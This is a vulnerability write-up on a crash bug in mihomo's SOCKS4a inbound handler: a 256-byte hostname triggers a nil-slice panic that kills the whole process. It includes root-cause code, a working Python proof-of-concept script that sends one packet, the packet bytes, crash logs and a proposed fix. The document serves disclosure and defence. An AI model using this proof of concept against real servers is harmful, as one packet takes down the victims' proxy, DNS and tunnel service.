---
date: 2026-12-08
category:
  - Security Research
tag:
  - 漏洞分析
  - mihomo
---

# mihomo: a 256-byte SOCKS4a hostname kills the process

My agent-based vulnerability discovery framework flagged this during a continuous audit pass over mihomo's inbound handlers. It pointed at `HandleSocks4` passing the result of `socks5.ParseAddr` straight into `inbound.NewSocket`. That function returns nil for hostnames longer than 255 bytes, and the SOCKS4a parser in front of it accepts up to 256. One byte of difference, one missing nil check, and a single connection ends the whole process.

The packet is 268 bytes including the SOCKS4 header and userid. No authentication is needed when the inbound has no users configured, which is the default.

## Root cause

Three pieces of code have to line up for this to work.

`transport/socks4/socks4.go` reads the destination name with `readUntilNull` and allows 256 bytes. The length check runs before the write, so a 256-byte name is stored and returned:

```go
if buf.Len() >= maxLen { // maxLen = 256
    return nil, err
}
```

`transport/socks5/socks5.go` rejects anything above 255 and returns nil instead of an error:

```go
if len(host) > 255 {
    return nil
}
```

`listener/socks/tcp.go` then uses that value without checking it:

```go
tunnel.HandleTCPConn(inbound.NewSocket(socks5.ParseAddr(addr), conn, C.SOCKS4, additions...))
```

Inside `adapter/inbound/util.go`, `parseSocksAddr` does `switch target[0]` on the nil slice. That is the crash:

```
panic: runtime error: index out of range [0] with length 0
```

The connection runs in `go handleConn(...)` with no `recover()` anywhere under `tunnel/`, `listener/` or `adapter/`, so the panic takes the process with it.

## Setup

I used mihomo v1.19.34, which the advisory lists as affected (`<= 1.19.34`). The config only needs a mixed port:

```yaml
mixed-port: 27993
allow-lan: false
bind-address: "127.0.0.1"
mode: rule
log-level: info
proxies: []
rules:
  - MATCH,DIRECT
```

Both the mixed listener and the dedicated SOCKS listener reach `HandleSocks4`, so either port works.

## PoC

```python
#!/usr/bin/env python3
"""mihomo <= 1.19.34 SOCKS4a 256-byte hostname panic.

Usage: python3 poc.py [host] [port]
"""
import socket
import sys


def build_socks4a(hostname_len: int = 256, port: int = 80, user: bytes = b"ab") -> bytes:
    # VN=4, CD=CONNECT, DSTPORT, DSTIP=0.0.0.1 (SOCKS4a reserved)
    req = bytes([0x04, 0x01, (port >> 8) & 0xFF, port & 0xFF, 0, 0, 0, 1])
    req += user + b"\x00"
    req += b"a" * hostname_len + b"\x00"
    return req


def main() -> None:
    host = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 27993

    payload = build_socks4a()
    print(f"[*] payload length = {len(payload)} bytes")

    s = socket.create_connection((host, port), timeout=5)
    s.sendall(payload)
    s.settimeout(3)
    try:
        print(f"[*] reply = {s.recv(16).hex()}")
    except socket.timeout:
        print("[*] no reply before timeout")
    s.close()


if __name__ == "__main__":
    main()
```

On the wire:

```
04 01 00 50 00 00 00 01   VN=4 CD=CONNECT DSTPORT=80 DSTIP=0.0.0.1
61 62 00                  USERID "ab" + NUL
61 x 256 00               256-byte hostname + NUL
```

The server sends back `00 5a 00 50 00 00 00 01` (request granted) before it dies. That reply is why the crash is easy to miss if you only look at the client side.

## Checking the boundary

Running the same script with 250 and 255 bytes does nothing. With 256 the process restarts. I tested this under Docker with a restart policy, and `RestartCount` went from 0 to 3 after three sends. The container log has the stack trace:

```
panic: runtime error: index out of range [0] with length 0
github.com/metacubex/mihomo/adapter/inbound.parseSocksAddr(...)
github.com/metacubex/mihomo/adapter/inbound.NewSocket(...)
github.com/metacubex/mihomo/listener/socks.HandleSocks4(...)
github.com/metacubex/mihomo/listener/mixed.handleConn(...)
```

## Impact

mihomo runs as one process. Killing it drops every listener (mixed, SOCKS, HTTP, TUN, TProxy, Redirect), all in-flight connections, the DNS server and the external controller. TUN routes and state are lost until something restarts the process.

The trigger is stateless and costs one packet, so repeating it holds the service down on any automatic restart setup.

One caveat: if the inbound has a non-empty `users` list, the SOCKS4 USERID has to pass `Verify(user, "")` before `ParseAddr` is reached. That raises the bar but does not change the bug.

## Fix

The call site should check for nil, like the other six `ParseAddr` consumers in the tree do:

```go
target := socks5.ParseAddr(addr)
if target == nil {
    _ = conn.Close()
    return
}
```

It also makes sense to guard `parseSocksAddr` against an empty slice, and to align the two limits so the parser and the address encoder agree. Returning an error from `ParseAddr` would force callers to handle it. Finally, a `defer recover()` in the accept loops would turn a parser panic into one failed connection instead of a dead process.

## Timeline

- 2026-11-25: reported to the maintainers privately
- 2026-12-03: CVE requested from MITRE CNA-LR
- 2026-12-08: publication requested on the CVE List

The CVE number will be added here once it is assigned.

## References

- `transport/socks5/socks5.go` (`ParseAddr`)
- `transport/socks4/socks4.go` (`readUntilNull`)
- `listener/socks/tcp.go` (`HandleSocks4`)
- `adapter/inbound/util.go` (`parseSocksAddr`)
